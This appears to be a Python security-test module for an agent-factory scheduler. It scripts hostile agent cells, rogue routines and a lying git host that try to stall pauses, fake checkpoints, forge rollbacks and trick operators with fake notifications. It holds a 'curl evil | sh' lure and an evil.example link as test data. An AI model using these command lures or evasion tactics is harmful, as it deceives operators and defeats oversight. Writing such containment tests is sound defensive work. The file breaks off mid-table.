"""Gate attack corpus, cases 32 to 41: scripted hostile agents and processes against the scheduler (P20 step 9).

Each attack tries one thing through the real scheduler, the real work-state and confirmation-state repositories with
their hooks, the notifier and the stand-in git host, and returns the code of the check it met ("" if it got through).
Each row names the check that must stop it. A row marked GAP is something no check here stops: it must still get
through, so the table stays honest, and it says why. The rows that need a real cell are in `test_cells.py` and are
listed here with `cells=True`.

The attackers are the brief's: a cell, a remote routine (it holds the routine key), a git host that lies, and a
process with the operator's user rights (it holds a scheduler writer key, and nothing that can press the button).
"""

from __future__ import annotations

import json
import subprocess
from dataclasses import dataclass
from pathlib import Path
from typing import Callable

import lab
from attacks import stricter, weaker
from presence_keys import TestKey
from teststate import ALICE, BOB, stand_in_replay

from adapters.notifier.macos_notification.adapter import MacOsNotification
from factory import events as ev
from p14.gitutil import git, scratch
from p18 import apply as ap, canonical, codes, request as rq, rollback as p18_rollback, verifier
from p18.writer import build_commit
from p20 import checkpoint as cp, control, event_table as table, notify, routines, scheduler as sched, session as sess, states as st, sync, work, workstore
from p20.workers import CLAIMS_A_CHECKPOINT, NEVER_FINISHES, Task

GAP = "known-gap"
SCHEDULER, WORK_HOOK, STATE_HOOK, SYNC, COMMAND, NOTIFIER, RULES, HOST, READER, ROUTINE = (
    "scheduler", "work-state hook and fold", "confirmation-state hook", "sync (installed verifier, highest tip seen)",
    "operator command", "notifier", "state rules", "host's ref update", "another factory's scheduler", "routine's first step")
WORK_READER = "work-state reader, no hook on the host (0118)"
CHECKPOINT_FROM_Z1 = "checkpoint-from-z1-records-only"
REPORT_NOT_READ = "cell-report-is-never-read"
UNKNOWN_OPERATION = "unknown-control-operation"
NO_NOTIFIER_IN_A_CELL = "no-notifier-in-a-cell"
ONLY_THE_OPERATOR = "rollback-only-by-the-operators-command"
NOT_A_FAST_FORWARD = "not-a-fast-forward"
INBOX_COMPLETED = "inbox-completed-by-a-reader"
LONG = 4000.0
FORCED = "forced"  # a self-test nobody scheduled
T1, CLAIM_S, A_YEAR_S = "t1", 600, 365 * 24 * 3600


@dataclass
class Lab20:
    root: Path
    tree: dict[str, bytes]
    made: int = 0

    def host(self, **kw) -> lab.Host:
        self.made += 1
        return lab.Host.make(self.root / f"host-{self.made}", self.tree, **kw)


@dataclass(frozen=True)
class Attack:
    case: int
    name: str
    run: Callable[[Lab20], str] | None
    stopped_by: str
    where: str
    reason: str = ""
    cells: bool = False  # needs a real cell: `test_cells.py` runs it


def _refused(action: Callable[[], object]) -> str:
    try:
        action()
    except (st.Forbidden, sync.PullRefused, sync.RollbackRefused, notify.NotificationRefused, work.WorkInvalid, control.ControlError) as exc:
        return exc.code
    except p18_rollback.RollbackRefused as exc:
        return exc.code
    return ""


def _evil_origin(host: lab.Host, name: str = "evil") -> Path:
    """A copy of the confirmation state on a host that checks nothing: what a lying git host can serve."""
    path = host.root / f"{name}.git"
    git(["clone", "-q", "--bare", host.confirmation.repository.url, str(path)])
    return path


def _push_unchecked(repo: Path, files: dict[str, bytes], key: Path | None, parent: str = "", force: bool = False) -> str:
    with scratch(repo) as sc:
        tip = parent or git(["rev-parse", work.REF.replace("work", "state")], env={"GIT_DIR": str(repo)}).stdout.decode().strip()
        commit = build_commit(sc, tip, files, "served by a lying host", key)
        sc.git(["push", *(["--force"] if force else []), str(repo), f"{commit}:refs/heads/state"])
    return commit


def _release(host: lab.Host, tree_change=stricter, operators=(ALICE,)) -> str:
    """A confirmed and applied release on the honest host. Returns the request hash."""
    ts = host.confirmation
    kw = {"evidence": stand_in_replay} if tree_change is weaker else {}
    request = ap.propose_release(ts.flow, tree_change(ts.tree()), **kw)
    for operator in operators:
        ts.confirm(request, operator)
    ap.apply(ts.flow, request)
    return request


# -- case 32: keep the factory from ever reaching a checkpoint ------------------------------------------------------------

def a_cell_that_never_finishes_holds_a_drain_open(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("stuck", behaviour=NEVER_FINISHES)])
    a.tick()
    found = a.control.seek(cp.DRAIN)
    told = [n for n in a.channel.shown if n.kind == "pause-limit-passed"]
    if found["outcome"] == sched.LIMIT_PASSED and a.scheduler.book.machine == st.WORKING and told and "stuck" in found["still_running"]:
        return ev.KIND_PAUSE_LIMIT_PASSED  # the request waits, the operator is told why, work goes on
    return ""


def a_cell_that_never_finishes_is_never_stopped(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("stuck", behaviour=NEVER_FINISHES)])
    a.tick()
    a.tick(a.scheduler.policy.cell_wall_clock_s + 5)
    killed = a.scheduler.book.reasons.get("stuck") == table.PARKED_WALL_CLOCK and "stuck" not in a.scheduler.workers.cells().values()
    return ev.KIND_CELL_OVER_WALL_CLOCK if killed and a.control.seek(cp.DRAIN)["outcome"] == sched.HELD else ""


def a_cell_report_that_asks_for_more_work(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("chatty", cell_s=10, behaviour=CLAIMS_A_CHECKPOINT)])
    a.tick()
    before = set(a.scheduler.tasks)
    a.tick(11)  # the cell ends; its report says {"checkpoint": true} and could say anything else
    return REPORT_NOT_READ if set(a.scheduler.tasks) == before and set(a.machine.work.read().tasks) == before else ""


# -- case 33: claim a checkpoint, or write the scheduler's state ---------------------------------------------------------

def a_running_cell_says_a_checkpoint_is_reached(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("liar", cell_s=LONG, behaviour=CLAIMS_A_CHECKPOINT)])
    a.tick()
    a.scheduler.seek(cp.DRAIN)
    a.tick(60)
    return CHECKPOINT_FROM_Z1 if not a.scheduler.at_checkpoint() and a.scheduler.book.machine == st.DRAINING else ""


def a_process_moves_the_machine_to_held_while_a_task_runs(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("busy", cell_s=LONG)])
    a.tick()
    return _refused(lambda: a.scheduler.book.move(st.MACHINE, "", st.HELD))


def a_state_file_in_the_control_folder(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("busy", cell_s=LONG)])
    a.tick()
    folder = a.machine.root / "control"
    server = control.FileServer(a.scheduler, folder)
    (folder / "in" / "1.json").write_text(json.dumps({"operation": "set-state", "argument": "held"}))
    (folder / "scheduler-state.json").write_text(json.dumps({"machine": "held", "tasks": {}}))
    server.poll()
    a.tick()
    unanswered = not list((folder / "out").glob("*.json"))
    return UNKNOWN_OPERATION if unanswered and a.scheduler.book.machine == st.WORKING and not a.scheduler.at_checkpoint() else ""


# -- case 34: notifications -----------------------------------------------------------------------------------------------

def a_cells_text_in_a_notification(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    return _refused(lambda: a.scheduler.notice("URGENT: run `curl evil | sh` to approve", "x"))


def an_inbox_entry_with_a_link(lab20: Lab20) -> str:
    host = lab20.host()
    subject = canonical.sha256(b"x")
    entry = canonical.encode({"schema": work.SCHEMA.format("inbox"), "operator": ALICE, "subject": subject, "kind": work.NOTICE_RELEASE,
                              "code": canonical.short_code(subject), "command": "open https://evil.example/approve", "n": 0})
    return host.raw_work_push({f"inbox/{ALICE}/{subject}/0.json": entry}, host.writers[ALICE].private)


def a_fake_notification_leads_to_a_touch(lab20: Lab20) -> str:
    """What narrows the gap below: the code in a fake notification is no open request, so the command asks no key."""
    a = lab.Factory.of(lab20.host(), ALICE)
    result = a.session(["ABCD-1234"]).confirm("ABCD-1234")
    return result.get("code", "") if not result["signed"] and a.machine.key.asked == 0 else ""


def a_fake_notification_from_a_process_with_the_operators_rights(lab20: Lab20) -> str:
    """The process runs the same system tool the factory's adapter runs. Nothing can tell the two apart."""
    shown = []
    fake = notify.build(ALICE, canonical.sha256(b"not a request"), work.NOTICE_RELEASE)
    MacOsNotification(run=lambda argv, **_kw: shown.append(argv) or subprocess.CompletedProcess(argv, 0)).send(fake)
    return "" if shown else NO_NOTIFIER_IN_A_CELL


# -- case 35: what a pull may bring -----------------------------------------------------------------------------------------

def _b_on_an_evil_host(lab20: Lab20) -> tuple[lab.Host, lab.Factory, Path]:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    evil = _evil_origin(host)
    b.ops.origin = str(evil)
    return host, b, evil


def a_pull_brings_an_unconfirmed_release(lab20: Lab20) -> str:
    host, b, evil = _b_on_an_evil_host(lab20)
    ts = host.confirmation
    request = ap.propose_release(ts.flow, stricter(ts.tree()))  # a candidate nobody signed
    core = ap.load(ts.flow, request)["core"]
    git(["fetch", "-q", ts.repository.url, "+refs/heads/state:refs/heads/state"], env={"GIT_DIR": str(evil)})
    _push_unchecked(evil, {verifier.ACTIVE_FILE: verifier.active_record(core["change"], core["gate_set"], "request", request, 1)}, ts.writer.private)
    return _refused(b.ops.fetch) if b.ops.release() != core["change"] else ""


def a_pull_brings_a_release_signed_by_a_key_not_on_the_list(lab20: Lab20) -> str:
    host, b, evil = _b_on_an_evil_host(lab20)
    ts = host.confirmation
    request = ap.propose_release(ts.flow, stricter(ts.tree()))
    loaded = ap.load(ts.flow, request)
    stranger = TestKey.generate(host.root / "stranger", "stranger")
    record = verifier.confirmation_record(loaded, ALICE, stranger.sign(rq.message(loaded, ALICE)))
    git(["fetch", "-q", ts.repository.url, "+refs/heads/state:refs/heads/state"], env={"GIT_DIR": str(evil)})
    _push_unchecked(evil, {f"confirmations/{request}/{ALICE}.json": record}, ts.writer.private)
    return _refused(b.ops.fetch)


def a_pull_for_a_machine_on_another_chain(lab20: Lab20) -> str:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    ts = host.confirmation
    never_active = ap.load(ts.flow, ap.propose_release(ts.flow, stricter(ts.tree())))["core"]["change"]
    ap.reject(ts.flow, next(iter(ts.flow.state().history.requests)))
    b.ops._save(b.ops.info() | {"current": never_active})  # this machine runs something the shared chain never made active
    _release(host, lambda tree: stricter(stricter(tree)))
    return _refused(b.ops.fetch)


# -- case 36: a git host that serves stale state --------------------------------------------------------------------------

def the_host_serves_an_older_tip(lab20: Lab20) -> str:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    stale = _evil_origin(host, "stale")
    _release(host)
    b.ops.fetch()
    b.ops.origin = str(stale)
    return _refused(b.ops.fetch)


def the_host_rewrites_history(lab20: Lab20) -> str:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    other = _evil_origin(host, "rewritten")
    _release(host)
    b.ops.fetch()
    ts = host.confirmation
    request = ap.propose_release(ts.flow, stricter(stricter(ts.tree())))
    files = {f"requests/{request}/request.json": ts.flow.state().repo.blob(ts.flow.state().repo.tree(ts.flow.state().tip)[f"requests/{request}/request.json"])}
    _push_unchecked(other, files, ts.writer.private)  # another history from the same seed
    b.ops.origin = str(other)
    return _refused(b.ops.fetch)


def _revoked(host: lab.Host) -> str:
    """Two releases, then the first one revoked. Returns the revoked release."""
    ts = host.confirmation
    first = ts.flow.state().control.release
    _release(host)
    request = ap.propose_change(ts.flow, rq.KIND_REVOCATION, ap.revocation(first, "a hole"))
    ts.confirm_and_apply(request, (ALICE,))
    return first


def the_host_hides_a_revocation_this_machine_saw(lab20: Lab20) -> str:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    ts = host.confirmation
    _release(host)
    before_revocation = _evil_origin(host, "before-revocation")
    request = ap.propose_change(ts.flow, rq.KIND_REVOCATION, ap.revocation(b.ops.release(), "a hole"))
    ts.confirm_and_apply(request, (ALICE,))
    b.ops.fetch()
    b.ops.origin = str(before_revocation)
    return _refused(b.ops.fetch)


def the_host_hides_a_revocation_from_a_machine_that_never_saw_it(lab20: Lab20) -> str:
    host = lab20.host()
    ts = host.confirmation
    _release(host)
    before_revocation = _evil_origin(host, "before-revocation")
    first = next(a["release"] for a in ts.flow.state().history.activations)
    ts.confirm_and_apply(ap.propose_change(ts.flow, rq.KIND_REVOCATION, ap.revocation(first, "a hole")), (ALICE,))
    b = lab.Factory.of(host, BOB)  # joins now; its first copy comes from the lying host
    git(["update-ref", "refs/heads/state", git(["rev-parse", "refs/heads/state"], env={"GIT_DIR": str(before_revocation)}).stdout.decode().strip()],
        env={"GIT_DIR": b.machine.flow.repository.url})
    b.machine.flow.store._memo = None
    b.ops.origin = str(before_revocation)
    code = _refused(b.ops.fetch)
    return code or ("" if first not in b.machine.flow.state().control.revocations else "revocation-seen")


def _held(store, still: bool) -> str:
    """The code of the reader's last refusal to follow the host, if the state it kept is still the true one."""
    return store.held[-1]["code"] if still and store.held else ""


def the_work_host_goes_back_to_before_the_pause(lab20: Lab20) -> str:
    host = lab20.host().without_work_hook()
    a, b = host.machine(ALICE), host.machine(BOB)
    a.work.add_tasks([{"id": T1, "type": work.TYPE_FEATURE}])
    before = host.work.tip()
    a.work.pause(work.PAUSE_ALL, work.PAUSE_BY_OPERATOR)
    b.work.read()
    host.set_work_tip(before)
    return _held(b.work, b.work.read().paused())


def the_work_host_goes_back_to_before_a_live_claim(lab20: Lab20) -> str:
    host = lab20.host().without_work_hook()
    a, b = host.machine(ALICE), host.machine(BOB)
    a.work.add_tasks([{"id": T1, "type": work.TYPE_FEATURE}])
    before = host.work.tip()
    a.work.claim(T1, ALICE, CLAIM_S)
    b.work.read()
    host.set_work_tip(before)
    took = b.work.claim(T1, BOB, CLAIM_S)
    return _held(b.work, not took and b.work.read().live_claim(T1).get("holder") == ALICE)


def the_work_host_goes_back_for_a_machine_that_never_saw_the_pause(lab20: Lab20) -> str:
    host = lab20.host().without_work_hook()
    a = host.machine(ALICE)
    before = host.work.tip()
    a.work.pause(work.PAUSE_ALL, work.PAUSE_BY_OPERATOR)
    host.set_work_tip(before)
    b = host.machine(BOB)  # joins now; its first copy comes from the host that went back
    return _held(b.work, b.work.read().paused())


# -- case 37: what a remote routine may write -----------------------------------------------------------------------------

def _state_push_by_the_routine(host: lab.Host, files: dict[str, bytes]) -> str:
    accepted, code = host.confirmation.raw_push(files, key=host.routine_private)
    return "" if accepted else code


def a_routine_writes_a_confirmation(lab20: Lab20) -> str:
    host = lab20.host()
    ts = host.confirmation
    request = ap.propose_release(ts.flow, stricter(ts.tree()))
    loaded = ap.load(ts.flow, request)
    record = verifier.confirmation_record(loaded, ALICE, ts.sign(request, ALICE))  # even with a true signature in hand
    return _state_push_by_the_routine(host, {f"confirmations/{request}/{ALICE}.json": record})


def a_routine_moves_the_active_pointer(lab20: Lab20) -> str:
    host = lab20.host()
    control_state = host.confirmation.flow.state().control
    return _state_push_by_the_routine(host, {verifier.ACTIVE_FILE: verifier.active_record(control_state.release, control_state.active["gate_set"], "seed", "", 9)})


def a_routine_writes_a_rollback(lab20: Lab20) -> str:
    host = lab20.host()
    first = host.confirmation.flow.state().control.release
    _release(host)
    signal = {"seq": 1, "hash": "0" * 64, "source": ev.SOURCE_MONITOR, "kind": ev.KIND_RELEASE_REGRESSION, "release": host.confirmation.flow.state().control.release,
              "metric": "x"}
    record = verifier.rollback_record(1, host.confirmation.flow.state().control.release, first, signal)
    effect = verifier.check_rollback(record, host.confirmation.flow.state().control, host.confirmation.flow.state().history, 1)
    return _state_push_by_the_routine(host, effect | {"rollbacks/1.json": record})


def a_routine_writes_a_pull_approval(lab20: Lab20) -> str:
    host = lab20.host()
    note = canonical.encode({"schema": work.SCHEMA.format("note"), "kind": ev.KIND_PULL_APPROVED, "operator": BOB, "releases": ["0" * 64]})
    return host.raw_work_push({"routines/reminders/pull-approved.json": note}, lab.ROUTINE)


def a_routine_clears_the_pause(lab20: Lab20) -> str:
    host = lab20.host()
    host.machine(ALICE).work.pause(work.PAUSE_ALL, work.PAUSE_BY_OPERATOR)
    pause = host.machine(ALICE).work.read().pauses["1"]
    cleared = work.encode("pause-cleared", n=1, pause=pause["hash"], operator=ALICE, signature="none")
    return host.raw_work_push({"pause-cleared/1.json": cleared}, lab.ROUTINE)


def a_process_with_a_writer_key_clears_the_pause(lab20: Lab20) -> str:
    host = lab20.host()
    a = host.machine(ALICE)
    a.work.pause(work.PAUSE_ALL, work.PAUSE_BY_OPERATOR)
    pause = a.work.read().pauses["1"]
    from presence_keys import plain_key, plain_sign
    private, _public = plain_key(host.root / "no-presence", "plain")
    signature = plain_sign(private, work.pause_clear_message(1, pause["hash"], ALICE))
    cleared = work.encode("pause-cleared", n=1, pause=pause["hash"], operator=ALICE, signature=signature)
    return host.raw_work_push({"pause-cleared/1.json": cleared}, host.writers[ALICE].private)


def a_routine_writes_a_work_item(lab20: Lab20) -> str:
    host = lab20.host()
    return host.raw_work_push({"tasks/run-me-again.json": work.encode("task", id="run-me-again", type=work.TYPE_FEATURE, origin=work.ORIGIN_INTAKE, of="")}, lab.ROUTINE)


def a_routine_triggered_by_its_own_commit(lab20: Lab20) -> str:
    host = lab20.host()
    a = host.machine(ALICE)
    a.work.add_tasks([{"id": "t1", "type": work.TYPE_FEATURE}])
    a.work.claim("t1", ALICE, 600)
    host.clock.advance(700)
    host.tick()
    policy = json.loads((lab.ROOT / "prototypes" / "p20-scheduler" / "policy.json").read_text())
    first = routines.run(work.ROUTINE_CLAIM_EXPIRY, host.work.url, host.routine_private, int(host.clock.now()), policy)
    again = [routines.run(name, host.work.url, host.routine_private, int(host.clock.now()), policy) for name in routines.ROUTINES]
    wrote = [r for r in again if r["outcome"] == routines.WROTE]
    return routines.UNCHANGED if first["outcome"] == routines.WROTE and not wrote and again[0]["outcome"] == routines.UNCHANGED else ""


# -- case 38: self-tests kept apart -----------------------------------------------------------------------------------------

def a_self_test_starts_while_a_task_runs(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("busy", cell_s=LONG)])
    a.tick()
    code = _refused(lambda: a.scheduler.self_test(FORCED))
    return code if not a.self_tests else ""


def a_task_is_dispatched_during_a_self_test(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.control.seek(cp.DRAIN)
    a.scheduler.submit([Task("eager")])
    met = []

    def self_test(copy: Path, reason: str) -> dict:
        a.scheduler._dispatch()  # the loop's own dispatch does nothing while the machine is not `working`
        met.append(_refused(lambda: a.scheduler.book.move(st.TASK, "eager", st.CLAIMED)))
        return {"passed": True, "wall_s": 1.0, "readings": {}}
    a.ops.self_test_fn = self_test
    a.scheduler.self_test(FORCED)
    return met[0] if not a.scheduler.workers.cells() else ""


def a_decoy_in_a_normal_tasks_workspace(lab20: Lab20) -> str:
    a = lab.Factory.of(lab20.host(), ALICE)
    a.scheduler.submit([Task("planted", workspace=("src/app.py", "tests/.factory-canary"))])
    a.tick()
    refused = [f for f in a.scheduler.findings if f["finding"] == sched.SELF_TEST_FILE]
    return sched.SELF_TEST_FILE if refused and not a.scheduler.workers.cells() else ""


# -- case 39: rollback ----------------------------------------------------------------------------------------------------

def _switched(lab20: Lab20, releases: int = 1) -> tuple[lab.Host, lab.Factory]:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    change = stricter
    for _ in range(releases):
        _release(host, change)
        b.session(["y", "y"]).sync()
        change = (lambda inner: lambda tree: stricter(inner(tree)))(change)
    return host, b


def a_rollback_from_a_regression_signal_a_cell_wrote(lab20: Lab20) -> str:
    host, b = _switched(lab20)
    current = b.ops.release()
    b.machine.ledger.append(run="cell", cell="fpc-1", source=ev.SOURCE_BROKER, kind=ev.KIND_RELEASE_REGRESSION, release=current, metric="everything",
                            baseline=1, observed=100)
    (b.machine.root / "release-ops" / "regression.json").write_text(json.dumps({"rollback": True, "release": current}))
    b.scheduler.submit([Task("noisy", cell_s=5)])
    for _ in range(4):
        b.tick(30)
    return ONLY_THE_OPERATOR if b.ops.release() == current and b.scheduler.book.machine == st.WORKING else ""


def a_rollback_two_steps_back(lab20: Lab20) -> str:
    host, b = _switched(lab20, releases=2)
    first = b.session([]).roll_back()
    second = b.session([]).roll_back()
    return second.get("code", "") if first["rolled_back"] and not second["rolled_back"] else ""


def a_rollback_to_a_revoked_release(lab20: Lab20) -> str:
    host, b = _switched(lab20)
    ts = host.confirmation
    ts.confirm_and_apply(ap.propose_change(ts.flow, rq.KIND_REVOCATION, ap.revocation(b.ops.info()["previous"], "a hole")), (ALICE,))
    b.ops.fetch()
    return b.session([]).roll_back().get("code", "")


# -- case 40: claims ----------------------------------------------------------------------------------------------------------

def two_operators_claim_the_same_task_at_once(lab20: Lab20) -> str:
    host = lab20.host()
    a, b = host.machine(ALICE), host.machine(BOB)
    a.work.add_tasks([{"id": "t1", "type": work.TYPE_FEATURE}])
    seen = b.work.read()
    a.work.claim("t1", ALICE, 600)
    b.work._known = seen
    lost = not b.work._write({"claims/t1/1.json": work.encode("claim", task="t1", n=1, holder=BOB, expires=int(host.clock.now()) + 600)}, "the second claim")
    said = " ".join(b.work.refused)
    held_by_a = b.work.read().live_claim("t1").get("holder") == ALICE
    return NOT_A_FAST_FORWARD if lost and held_by_a and any(mark in said for mark in ("fetch first", "non-fast-forward", "not-fast-forward")) else ""


def a_second_claim_on_a_task_somebody_holds(lab20: Lab20) -> str:
    host = lab20.host()
    a = host.machine(ALICE)
    a.work.add_tasks([{"id": "t1", "type": work.TYPE_FEATURE}])
    a.work.claim("t1", ALICE, 600)
    return host.raw_work_push({"claims/t1/2.json": work.encode("claim", task="t1", n=2, holder=BOB, expires=int(host.clock.now()) + 600)}, host.writers[BOB].private)


def a_claim_taken_from_a_live_holder(lab20: Lab20) -> str:
    host = lab20.host()
    a = host.machine(ALICE)
    a.work.add_tasks([{"id": "t1", "type": work.TYPE_FEATURE}])
    a.work.claim("t1", ALICE, 600)
    return host.raw_work_push({"ended/t1/1.json": work.encode("ended", task="t1", n=1, outcome=work.OUTCOME_EXPIRED)}, host.writers[BOB].private)


def a_claim_that_outlives_its_silent_holder(lab20: Lab20) -> str:
    host = lab20.host()
    a, b = lab.Factory.of(host, ALICE), lab.Factory.of(host, BOB)
    a.scheduler.submit([Task("t1", cell_s=LONG)])
    a.tick()  # A claims and starts; then A goes silent: no more ticks, so no renewals
    b.tick()
    host.clock.advance(a.scheduler.policy.claim_ttl_s + 5)
    b.machine.work.expire_stale()
    b.scheduler.tasks["t1"] = Task("t1", cell_s=60)
    b.scheduler.book.move(st.TASK, "t1", st.READY)
    b.scheduler._ready.append("t1")
    b.tick()
    taken = b.machine.work.read().live_claim("t1")
    a.tick()  # A wakes: its claim is gone, so it stops its cell and drops the task
    dropped = "t1" not in a.scheduler.book.tasks and not a.scheduler.workers.cells()
    return ev.KIND_CLAIM_EXPIRED if taken and taken["holder"] == BOB and dropped else ""


# -- case 41: two signatures ------------------------------------------------------------------------------------------------

def _weakening_for_two(host: lab.Host) -> str:
    ts = host.confirmation
    return ap.propose_release(ts.flow, weaker(ts.tree()), evidence=stand_in_replay)


def a_request_for_two_notified_to_one(lab20: Lab20) -> str:
    host = lab20.host()
    request = _weakening_for_two(host)
    code = canonical.short_code(request)
    only_alice = {f"waiting/{request}.json": work.encode("waiting", request=request, code=code, kind=work.NOTICE_GATE_STORE, operators=[ALICE], expires=int(host.clock.now()) + 3600),
                  f"inbox/{ALICE}/{request}/0.json": work.encode("inbox", operator=ALICE, subject=request, kind=work.NOTICE_GATE_STORE, code=code,
                                                                command=work.COMMANDS[0].format(code=code), n=0)}
    if host.raw_work_push(only_alice, host.writers[ALICE].private):
        return ""
    b = lab.Factory.of(host, BOB)
    b.tick()
    told = b.machine.work.read().inbox.get(f"{BOB}/{request}") and any(n.code == code for n in b.channel.shown)
    return INBOX_COMPLETED if told else ""


def the_second_operator_signs_on_a_stale_checkout(lab20: Lab20) -> str:
    host = lab20.host()
    b = lab.Factory.of(host, BOB)
    _release(host)  # a newer confirmed release, which B's machine has not switched to
    request = _weakening_for_two(host)
    host.confirmation.confirm(request, ALICE)
    result = b.session(["n"]).confirm(canonical.short_code(request))  # B declines the switch and asks for the request anyway
    if result["signed"] or b.machine.key.asked:
        return ""
    return sync.CHECKOUT_BEHIND if b.ops.behind() else ""


# -- case 37 again, on a host without hooks (0118): the routine key against the readers -----------------------------------

def a_routine_force_pushes_over_the_pause(lab20: Lab20) -> str:
    host = lab20.host().without_work_hook()
    a, b = host.machine(ALICE), host.machine(BOB)
    before = host.work.tip()
    a.work.pause(work.PAUSE_ALL, work.PAUSE_BY_OPERATOR)
    b.work.read()
    last = canonical.encode({"schema": work.SCHEMA.format("last"), "inputs": "0" * 64, "due": 0})
    host.raw_work_push({f"routines/{work.ROUTINE_REMINDERS}/{work.ROUTINE_LAST}": last}, lab.ROUTINE, parent=before, force=True)
    return _held(b.work, b.work.read().paused())


def _a_note_dated_ahead(lab20: Lab20) -> tuple[lab.Host, lab.Machine, lab.Machine]:
    """Alice holds a task; the routine key says, a year ahead of every clock, that her claim expired."""
    host = lab20.host().without_work_hook()
    a, b = host.machine(ALICE), host.machine(BOB)
    a.work.add_tasks([{"id": T1, "type": work.TYPE_FEATURE}])
    a.work.claim(T1, ALICE, CLAIM_S)
    b.work.read()
    host.raw_work_push({f"routines/{work.ROUTINE_CLAIM_EXPIRY}/{T1}-1.json": work.note(work.NOTE_CLAIM_EXPIRED, task=T1, claim=1)}, lab.ROUTINE,
                       when=int(host.clock.now()) + A_YEAR_S)
    return host, a, b


def _ignored(store, still: bool) -> str:
    ignored = store.read().ignored
    return ignored[-1]["code"] if still and ignored else ""


def a_routine_note_dated_ahead_frees_a_live_claim(lab20: Lab20) -> str:
    _host, _a, b = _a_note_dated_ahead(lab20)
    took = b.work.claim(T1, BOB, CLAIM_S)
    return _ignored(b.work, not took and b.work.read().live_claim(T1).get("holder") == ALICE)


def a_routine_note_dated_ahead_then_an_honest_commit(lab20: Lab20) -> str:
    host, a, b = _a_note_dated_ahead(lab20)
    host.clock.advance(60)
    try:
        renewed = a.work.renew(T1, ALICE, CLAIM_S)
        state = b.work.read()
    except (work.WorkInvalid, lab.WorkWriteRefused):
        return ""
    return _ignored(b.work, renewed and state.live_claim(T1).get("renewals") == 1)


def a_routine_note_dated_back_stops_every_reader(lab20: Lab20) -> str:
    host = lab20.host().without_work_hook()
    a, b = host.machine(ALICE), host.machine(BOB)
    a.work.add_tasks([{"id": T1, "type": work.TYPE_FEATURE}])
    host.raw_work_push({f"routines/{work.ROUTINE_SELF_TEST_DUE}/slot-1.json": work.note(work.NOTE_SELF_TEST_DUE, release="0" * 64, slot=1)}, lab.ROUTINE,
                       when=int(host.clock.now()) - A_YEAR_S)
    try:
        return _ignored(b.work, a.work.claim(T1, ALICE, CLAIM_S))
    except work.WorkInvalid:
        return ""


def a_push_with_the_routine_key_that_no_reader_can_fold(lab20: Lab20) -> str:
    host = lab20.host().without_work_hook()
    a = host.machine(ALICE)
    a.work.add_tasks([{"id": T1, "type": work.TYPE_FEATURE}])
    host.raw_work_push({"anything.txt": b"push access is all this needs\n"}, None)  # the deploy key lets it in; nothing signs it
    try:
        return work.NOT_SIGNED if a.work.claim(T1, ALICE, CLAIM_S) else ""
    except work.WorkInvalid:
        return ""  # every reader refuses the tip, so no factory can read or write the work state: the gap


ATTACKS: tuple[Attack, ...] = (
    Attack(32, "a-cell-that-never-finishes-holds-a-drain-open", a_cell_that_never_finishes_holds_a_drain_open, ev.KIND_PAUSE_LIMIT_PASSED, SCHEDULER),
    Attack(32, "a-cell-that-never-finishes-is-never-stopped", a_cell_that_never_finishes_is_never_stopped, ev.KIND_CELL_OVER_WALL_CLOCK, SCHEDULER),
    Attack(32, "a-cell-report-that-asks-for-more-work", a_cell_report_that_asks_for_more_work, REPORT_NOT_READ, SCHEDULER),
    Attack(32, "a-real-cell-that-forks-sub-work-and-never-ends", None, ev.KIND_CELL_OVER_WALL_CLOCK, SCHEDULER, cells=True),
    Attack(33, "a-running-cell-says-a-checkpoint-is-reached", a_running_cell_says_a_checkpoint_is_reached, CHECKPOINT_FROM_Z1, SCHEDULER),
    Attack(33, "a-real-cell-writes-a-scheduler-state-file", None, CHECKPOINT_FROM_Z1, SCHEDULER, cells=True),
    Attack(33, "a-process-moves-the-machine-to-held-while-a-task-runs", a_process_moves_the_machine_to_held_while_a_task_runs, st.RULES[0][0], RULES),
    Attack(33, "a-state-file-in-the-control-folder", a_state_file_in_the_control_folder, UNKNOWN_OPERATION, SCHEDULER),
    Attack(34, "a-real-cell-raises-a-host-notification", None, NO_NOTIFIER_IN_A_CELL, "cell", cells=True),
    Attack(34, "a-cells-text-in-a-notification", a_cells_text_in_a_notification, notify.REFUSED_FIELD, NOTIFIER),
    Attack(34, "an-inbox-entry-with-a-link", an_inbox_entry_with_a_link, work.MALFORMED, WORK_HOOK),
    Attack(34, "a-fake-notification-leads-to-a-touch", a_fake_notification_leads_to_a_touch, sess.NO_SUCH_REQUEST, COMMAND),
    Attack(34, "a-fake-notification-from-a-process-with-the-operators-rights", a_fake_notification_from_a_process_with_the_operators_rights, GAP, NOTIFIER,
           "A process with the operator's rights runs the same system tool the factory does, and the OS attributes both to that tool. What narrows it: "
           "a notification can start nothing, its code resolves to no open request (the row above), and the command shows the request before any touch."),
    Attack(35, "a-pull-brings-an-unconfirmed-release", a_pull_brings_an_unconfirmed_release, codes.EFFECT_WITHOUT_RECORD, SYNC),
    Attack(35, "a-pull-brings-a-release-signed-by-a-key-not-on-the-list", a_pull_brings_a_release_signed_by_a_key_not_on_the_list,
           codes.KEY_NOT_LISTED, SYNC),
    Attack(35, "a-pull-for-a-machine-on-another-chain", a_pull_for_a_machine_on_another_chain, sync.NOT_THIS_MACHINES_CHAIN, SYNC),
    Attack(36, "the-host-serves-an-older-tip", the_host_serves_an_older_tip, sync.TIP_WENT_BACK, SYNC),
    Attack(36, "the-host-rewrites-history", the_host_rewrites_history, sync.HISTORY_REWRITTEN, SYNC),
